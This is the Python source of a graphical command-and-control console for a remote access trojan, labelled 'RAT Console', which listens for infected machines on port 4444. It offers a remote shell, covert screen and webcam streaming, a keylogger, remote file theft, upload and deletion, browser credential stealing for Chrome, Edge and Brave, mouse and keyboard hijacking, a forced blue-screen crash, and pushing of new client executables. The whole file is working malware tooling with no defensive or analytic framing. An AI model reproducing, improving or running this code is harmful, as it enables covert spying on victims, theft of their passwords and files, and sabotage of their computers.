import socket, struct, threading, os, time, json
import tkinter as tk
from tkinter import ttk, filedialog, messagebox

from PIL import Image, ImageTk
import io

HOST, PORT = "0.0.0.0", 4444
VIDEO_PORT = 4446
CAPTURES = "captures"
os.makedirs(CAPTURES, exist_ok=True)

def recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf

def recv_frame(s):
    hdr = recv_exact(s, 4)
    if not hdr:
        return None
    (n,) = struct.unpack(">I", hdr)
    return recv_exact(s, n)

def send_frame(s, data: bytes):
    try:
        s.sendall(struct.pack(">I", len(data)) + data)
        return True
    except Exception:
        return False

class Client:
    def __init__(self, conn, addr):
        self.conn = conn
        self.addr = addr
        self.label = f"{addr[0]}:{addr[1]}"
        self.lock = threading.Lock()
        self.alive = True

    def send(self, data: bytes):
        with self.lock:
            ok = send_frame(self.conn, data)
            if not ok:
                self.alive = False
            return ok

class App:
    def __init__(self, root):
        self.root = root
        self.root.title("RAT Console")
        self.root.geometry("1200x760")

        self.clients = {}
        self.selected_client = None
        self.video_client = None      # which client streams video
        self.video_sock = None
        self.video_running = False
        self.video_mode = None        # "screen" | "cam"
        self.video_imgtk = None
        self.video_photo_ref = None
        self.last_frame_size = (800, 500)

        top = tk.Frame(root)
        top.pack(fill="x", padx=4, pady=4)

        tk.Label(top, text="Client:").pack(side="left")
        self.client_var = tk.StringVar()
        self.client_combo = ttk.Combobox(top, textvariable=self.client_var, state="readonly", width=30)
        self.client_combo.pack(side="left", padx=4)
        self.client_combo.bind("<<ComboboxSelected>>", self.on_client_select)

        tk.Button(top, text="Kill Persistence", bg="#a33", fg="white",
                  command=self.on_kill).pack(side="right", padx=4)
        tk.Button(top, text="Refresh", command=self.refresh_clients).pack(side="right", padx=4)

        self.nb = ttk.Notebook(root)
        self.nb.pack(fill="both", expand=True, padx=4, pady=4)

        self.build_shell_tab()
        self.build_screen_live_tab()
        self.build_cam_live_tab()
        self.build_keylog_tab()
        self.build_files_tab()
        self.build_steal_tab()
        self.build_mouse_tab()
        self.build_keyboard_tab()
        self.build_misc_tab()

        threading.Thread(target=self.control_listener, daemon=True).start()
        threading.Thread(target=self.video_listener, daemon=True).start()

    # ==================== TABS ====================
    def build_shell_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Shell")
        self.shell_out = tk.Text(f, bg="#111", fg="#0f0", font=("Consolas", 10))
        self.shell_out.pack(fill="both", expand=True)
        row = tk.Frame(f); row.pack(fill="x")
        self.shell_in = tk.Entry(row, bg="#111", fg="#0f0", font=("Consolas", 10))
        self.shell_in.pack(side="left", fill="x", expand=True, padx=4, pady=4)
        self.shell_in.bind("<Return>", self.on_shell_enter)
        tk.Button(row, text="Send", command=self.on_shell_enter).pack(side="right", padx=4)

    def build_screen_live_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Screen Live")
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Button(row, text="Start Screen", command=lambda: self.start_video("screen")).pack(side="left", padx=2)
        tk.Button(row, text="Stop", command=self.stop_video).pack(side="left", padx=2)
        self.screen_label = tk.Label(f, bg="black")
        self.screen_label.pack(fill="both", expand=True, padx=4, pady=4)
        self.screen_label.bind("<Button-1>", lambda e: self.on_viewer_click(e, "screen"))
        self.screen_label.bind("<Button-3>", lambda e: self.on_viewer_rightclick(e, "screen"))
        self.screen_label.bind("<MouseWheel>", lambda e: self.on_viewer_scroll(e))

    def build_cam_live_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Cam Live")
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Button(row, text="Start Cam", command=lambda: self.start_video("cam")).pack(side="left", padx=2)
        tk.Button(row, text="Stop", command=self.stop_video).pack(side="left", padx=2)
        self.cam_label = tk.Label(f, bg="black")
        self.cam_label.pack(fill="both", expand=True, padx=4, pady=4)

    def build_keylog_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Keylogger")
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Button(row, text="Start", command=lambda: self.send_cmd("KEYLOG|start")).pack(side="left", padx=2)
        tk.Button(row, text="Stop", command=lambda: self.send_cmd("KEYLOG|stop")).pack(side="left", padx=2)
        self.keylog_text = tk.Text(f, bg="#111", fg="#0f0", font=("Consolas", 10))
        self.keylog_text.pack(fill="both", expand=True)

    def build_files_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Files")
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Label(row, text="Path:").pack(side="left")
        self.files_path = tk.Entry(row); self.files_path.insert(0, "C:\\Users")
        self.files_path.pack(side="left", fill="x", expand=True, padx=4)
        tk.Button(row, text="List", command=self.on_files_list).pack(side="left", padx=2)
        tk.Button(row, text="Up", command=self.on_files_up).pack(side="left", padx=2)

        cols = ("name", "type", "size", "mtime")
        self.files_tree = ttk.Treeview(f, columns=cols, show="headings")
        for c in cols:
            self.files_tree.heading(c, text=c.capitalize())
            self.files_tree.column(c, width=120)
        self.files_tree.pack(fill="both", expand=True)
        self.files_tree.bind("<Double-1>", self.on_files_double)

        row2 = tk.Frame(f); row2.pack(fill="x", padx=4, pady=2)
        tk.Button(row2, text="Download", command=self.on_files_download).pack(side="left", padx=2)
        tk.Button(row2, text="Upload", command=self.on_files_upload).pack(side="left", padx=2)
        tk.Button(row2, text="Delete", command=self.on_files_delete).pack(side="left", padx=2)
        self.files_status = tk.Label(f, text=""); self.files_status.pack(anchor="w", padx=4)

    def build_steal_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Steal")
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        for b in ("chrome", "edge", "brave", "all"):
            tk.Button(row, text=b.capitalize(), command=lambda bb=b: self.on_steal(bb)).pack(side="left", padx=2)
        self.steal_log = tk.Text(f, bg="#111", fg="#0f0", font=("Consolas", 9))
        self.steal_log.pack(fill="both", expand=True)

    def build_mouse_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Mouse")
        info = tk.Label(f, text="Click the pad to send absolute click. Drag = move. Wheel = scroll.")
        info.pack(anchor="w", padx=4, pady=2)

        self.mouse_pad = tk.Canvas(f, bg="#222", width=800, height=500)
        self.mouse_pad.pack(fill="both", expand=True, padx=4, pady=4)
        self.mouse_pad.bind("<Button-1>", self.on_pad_left)
        self.mouse_pad.bind("<Button-3>", self.on_pad_right)
        self.mouse_pad.bind("<B1-Motion>", self.on_pad_drag)
        self.mouse_pad.bind("<MouseWheel>", self.on_pad_wheel)

        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Button(row, text="Lock Cursor", command=lambda: self.send_cmd("MOUSELOCK|on")).pack(side="left", padx=2)
        tk.Button(row, text="Unlock Cursor", command=lambda: self.send_cmd("MOUSELOCK|off")).pack(side="left", padx=2)
        tk.Button(row, text="Middle Click", command=lambda: self.send_cmd("MOUSE|click|middle")).pack(side="left", padx=2)

    def build_keyboard_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Keyboard")
        tk.Label(f, text="Scramble: every physical keypress is replaced by the next char of the phrase.").pack(anchor="w", padx=4, pady=2)
        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Label(row, text="Phrase:").pack(side="left")
        self.phrase_entry = tk.Entry(row, width=40); self.phrase_entry.insert(0, "Diddy6767")
        self.phrase_entry.pack(side="left", padx=4)
        tk.Button(row, text="Start Scramble", command=self.on_scramble).pack(side="left", padx=2)

        row2 = tk.Frame(f); row2.pack(fill="x", padx=4, pady=2)
        tk.Button(row2, text="Disable Keyboard", bg="#a33", fg="white",
                  command=lambda: self.send_cmd("KEY|disable")).pack(side="left", padx=2)
        tk.Button(row2, text="Enable Keyboard",
                  command=lambda: self.send_cmd("KEY|enable")).pack(side="left", padx=2)
        tk.Button(row2, text="Reset", command=lambda: self.send_cmd("KEY|reset")).pack(side="left", padx=2)

        row3 = tk.Frame(f); row3.pack(fill="x", padx=4, pady=2)
        tk.Button(row3, text="Sound ON", command=lambda: self.send_cmd("KEY|sound|on")).pack(side="left", padx=2)
        tk.Button(row3, text="Sound OFF", command=lambda: self.send_cmd("KEY|sound|off")).pack(side="left", padx=2)

        self.kb_log = tk.Text(f, bg="#111", fg="#0f0", font=("Consolas", 9))
        self.kb_log.pack(fill="both", expand=True, padx=4, pady=4)

    def build_misc_tab(self):
        f = tk.Frame(self.nb); self.nb.add(f, text="Misc")
        tk.Button(f, text="Trigger BSOD", bg="#a33", fg="white",
                  command=lambda: self.send_cmd("BSOD|")).pack(anchor="w", padx=4, pady=2)

        row = tk.Frame(f); row.pack(fill="x", padx=4, pady=2)
        tk.Label(row, text="Audio path:").pack(side="left")
        self.audio_path = tk.Entry(row); self.audio_path.pack(side="left", fill="x", expand=True, padx=4)
        tk.Button(row, text="Play", command=lambda: self.send_cmd(f"AUDIO|{self.audio_path.get()}")).pack(side="left", padx=2)

        row2 = tk.Frame(f); row2.pack(fill="x", padx=4, pady=2)
        tk.Label(row2, text="Media path:").pack(side="left")
        self.media_path = tk.Entry(row2); self.media_path.pack(side="left", fill="x", expand=True, padx=4)
        tk.Button(row2, text="Open", command=lambda: self.send_cmd(f"MEDIA|{self.media_path.get()}")).pack(side="left", padx=2)

        row3 = tk.Frame(f); row3.pack(fill="x", padx=4, pady=2)
        tk.Button(row3, text="Push update/client.exe", command=self.on_push_update).pack(side="left", padx=2)

    # ==================== LISTENERS ====================
    def control_listener(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, PORT))
        srv.listen(5)
        while True:
            conn, addr = srv.accept()
            c = Client(conn, addr)
            self.clients[c.label] = c
            threading.Thread(target=self.client_reader, args=(c,), daemon=True).start()
            self.root.after(0, self.refresh_clients)

    def client_reader(self, c: Client):
        while c.alive:
            data = c.recv() if hasattr(c, "recv") else recv_frame(c.conn)
            if data is None:
                c.alive = False
                self.root.after(0, self.refresh_clients)
                break
            self.root.after(0, lambda d=data, cc=c: self.on_client_data(cc, d))

    def video_listener(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, VIDEO_PORT))
        srv.listen(5)
        while True:
            conn, addr = srv.accept()
            threading.Thread(target=self.video_reader, args=(conn, addr), daemon=True).start()

    def video_reader(self, conn, addr):
        while True:
            data = recv_frame(conn)
            if data is None:
                break
            try:
                img = Image.open(io.BytesIO(data))
                self.root.after(0, lambda i=img: self.update_video_frame(i))
            except Exception:
                pass
        try:
            conn.close()
        except Exception:
            pass

    # ==================== CLIENT MGMT ====================
    def refresh_clients(self):
        labels = [l for l, c in self.clients.items() if c.alive]
        self.client_combo["values"] = labels
        if labels and self.client_var.get() not in labels:
            self.client_var.set(labels[0])
            self.on_client_select()

    def on_client_select(self, _=None):
        self.selected_client = self.clients.get(self.client_var.get())

    def send_cmd(self, cmd: str):
        c = self.selected_client
        if not c:
            messagebox.showwarning("No client", "Select a client first.")
            return
        c.send(cmd.encode())

    def on_kill(self):
        c = self.selected_client
        if not c:
            return
        if messagebox.askyesno("Kill", "Remove persistence and exit?"):
            c.send(b"KILL|")
            c.alive = False
            self.refresh_clients()

    def on_client_data(self, c: Client, data: bytes):
        if data == b"END":
            return
        if data.startswith(b"IMG"):
            fn = os.path.join(CAPTURES, f"{c.addr[0]}_{int(time.time()*1000)}.jpg")
            with open(fn, "wb") as f:
                f.write(data[3:])
        elif data.startswith(b"KEYS"):
            self.keylog_text.insert("end", data[4:].decode(errors="replace"))
            self.keylog_text.see("end")
        elif data.startswith(b"STEAL"):
            fn = os.path.join(CAPTURES, f"{c.addr[0]}_{int(time.time()*1000)}_steal.json")
            with open(fn, "wb") as f:
                f.write(data[5:])
            self.steal_log.insert("end", f"[steal] {fn}\n"); self.steal_log.see("end")
        elif data.startswith(b"FILES"):
            self.on_files_data(data[5:])
        elif data.startswith(b"PULL"):
            rest = data[4:]
            idx = rest.find(b"\x00")
            path = rest[:idx].decode(errors="replace")
            blob = rest[idx+1:]
            self.on_pull_data(path, blob)
        elif data.startswith(b"PUSH_OK"):
            self.files_status.config(text="upload ok")
        elif data.startswith(b"PUSH_ERR"):
            self.files_status.config(text=data.decode(errors="replace"))
        else:
            self.shell_out.insert("end", data.decode(errors="replace") + "\n")
            self.shell_out.see("end")
            self.kb_log.insert("end", data.decode(errors="replace") + "\n")
            self.kb_log.see("end")

    # ==================== SHELL ====================
    def on_shell_enter(self, _=None):
        cmd = self.shell_in.get()
        if not cmd:
            return
        self.shell_in.delete(0, "end")
        self.shell_out.insert("end", f"> {cmd}\n"); self.shell_out.see("end")
        self.send_cmd(cmd)

    # ==================== VIDEO ====================
    def start_video(self, mode):
        c = self.selected_client
        if not c:
            messagebox.showwarning("No client", "Select a client first.")
            return
        self.video_client = c
        self.video_mode = mode
        self.video_running = True
        # tell client to start streaming over video socket
        c.send(f"VIDEO|{mode}".encode())
        # open our own connection to video port from client-side is not needed;
        # client pushes to its own video socket to our server
        self.video_loop()

    def video_loop(self):
        # video frames arrive on video_listener; nothing to poll here
        pass

    def stop_video(self):
        self.video_running = False
        if self.video_client:
            self.video_client.send(b"VIDEO|stop")
        self.video_mode = None

    def update_video_frame(self, img: Image.Image):
        if not self.video_running:
            return
        label = self.screen_label if self.video_mode == "screen" else self.cam_label
        # scale to fit label area
        w, h = 800, 500
        img2 = img.copy()
        img2.thumbnail((w, h))
        photo = ImageTk.PhotoImage(img2)
        label.configure(image=photo)
        label.image = photo
        self.last_frame_size = (img.width, img.height)

    # ==================== VIEWER CLICK / MOUSE ====================
    def _map_to_remote(self, x, y, widget):
        ww = widget.winfo_width()
        wh = widget.winfo_height()
        rw, rh = self.last_frame_size
        if ww <= 0 or wh <= 0 or rw <= 0 or rh <= 0:
            return None
        rx = int(x * rw / ww)
        ry = int(y * rh / wh)
        return rx, ry

    def on_viewer_click(self, e, mode):
        pt = self._map_to_remote(e.x, e.y, self.screen_label if mode == "screen" else self.cam_label)
        if pt:
            self.send_cmd(f"MOUSE|moveabs|{pt[0]}|{pt[1]}")
            self.send_cmd("MOUSE|click|left")

    def on_viewer_rightclick(self, e, mode):
        pt = self._map_to_remote(e.x, e.y, self.screen_label if mode == "screen" else self.cam_label)
        if pt:
            self.send_cmd(f"MOUSE|moveabs|{pt[0]}|{pt[1]}")
            self.send_cmd("MOUSE|click|right")

    def on_viewer_scroll(self, e):
        delta = 120 if e.delta > 0 else -120
        self.send_cmd(f"MOUSE|scroll|{delta}")

    def on_pad_left(self, e):
        self.send_cmd(f"MOUSE|moveabs|{e.x}|{e.y}")
        self.send_cmd("MOUSE|click|left")

    def on_pad_right(self, e):
        self.send_cmd(f"MOUSE|moveabs|{e.x}|{e.y}")
        self.send_cmd("MOUSE|click|right")

    def on_pad_drag(self, e):
        self.send_cmd(f"MOUSE|moveabs|{e.x}|{e.y}")

    def on_pad_wheel(self, e):
        delta = 120 if e.delta > 0 else -120
        self.send_cmd(f"MOUSE|scroll|{delta}")

    # ==================== FILES ====================
    def on_files_list(self):
        self.send_cmd(f"FILES|{self.files_path.get()}")

    def on_files_up(self):
        p = self.files_path.get()
        p = os.path.dirname(p)
        self.files_path.delete(0, "end"); self.files_path.insert(0, p)
        self.send_cmd(f"FILES|{p}")

    def on_files_data(self, raw: bytes):
        try:
            d = json.loads(raw.decode(errors="replace"))
        except Exception:
            self.files_status.config(text="bad response"); return
        if "error" in d:
            self.files_status.config(text=d["error"]); return
        self.files_path.delete(0, "end"); self.files_path.insert(0, d["path"])
        for row in self.files_tree.get_children():
            self.files_tree.delete(row)
        for e in d["entries"]:
            self.files_tree.insert("", "end", values=(
                e["name"], "dir" if e["dir"] else "file", e["size"], e["mtime"]))

    def on_files_double(self, _):
        sel = self.files_tree.selection()
        if not sel: return
        name = self.files_tree.item(sel[0], "values")[0]
        path = os.path.join(self.files_path.get(), name)
        self.files_path.delete(0, "end"); self.files_path.insert(0, path)
        self.send_cmd(f"FILES|{path}")

    def on_files_download(self):
        sel = self.files_tree.selection()
        if not sel: return
        name = self.files_tree.item(sel[0], "values")[0]
        path = os.path.join(self.files_path.get(), name)
        self.files_status.config(text=f"pulling {path}...")
        self.send_cmd(f"PULL|{path}")

    def on_pull_data(self, path, blob):
        base = os.path.basename(path)
        local = os.path.join(CAPTURES, base)
        with open(local, "wb") as f:
            f.write(blob)
        self.files_status.config(text=f"saved {local} ({len(blob)} bytes)")

    def on_files_upload(self):
        local = filedialog.askopenfilename()
        if not local: return
        remote = os.path.join(self.files_path.get(), os.path.basename(local)).replace("/", "\\")
        c = self.selected_client
        if not c: return
        with open(local, "rb") as f:
            blob = f.read()
        c.send(f"PUSH|{remote}".encode())
        c.send(blob)
        self.files_status.config(text=f"pushing {remote} ({len(blob)} bytes)")

    def on_files_delete(self):
        sel = self.files_tree.selection()
        if not sel: return
        name = self.files_tree.item(sel[0], "values")[0]
        path = os.path.join(self.files_path.get(), name)
        if messagebox.askyesno("Delete", f"delete {path}?"):
            self.send_cmd(f'SHELL|del "{path}"')
            self.root.after(500, self.on_files_list)

    # ==================== STEAL ====================
    def on_steal(self, b):
        self.send_cmd(f"STEAL|{b}")
        self.steal_log.insert("end", f"> STEAL|{b}\n"); self.steal_log.see("end")

    # ==================== KEYBOARD ====================
    def on_scramble(self):
        phrase = self.phrase_entry.get()
        if not phrase:
            return
        self.send_cmd(f"KEY|scramble|{phrase}")
        self.kb_log.insert("end", f"> scramble with {phrase}\n"); self.kb_log.see("end")

    # ==================== UPDATE ====================
    def on_push_update(self):
        p = "update/client.exe"
        if not os.path.exists(p):
            messagebox.showerror("Missing", "no update/client.exe"); return
        c = self.selected_client
        if not c: return
        with open(p, "rb") as f:
            blob = f.read()
        c.send(b"__UPDATE__")
        c.send(struct.pack(">I", len(blob)) + blob)
        messagebox.showinfo("Update", f"pushed {len(blob)} bytes")

if __name__ == "__main__":
    root = tk.Tk()
    app = App(root)
    root.mainloop()
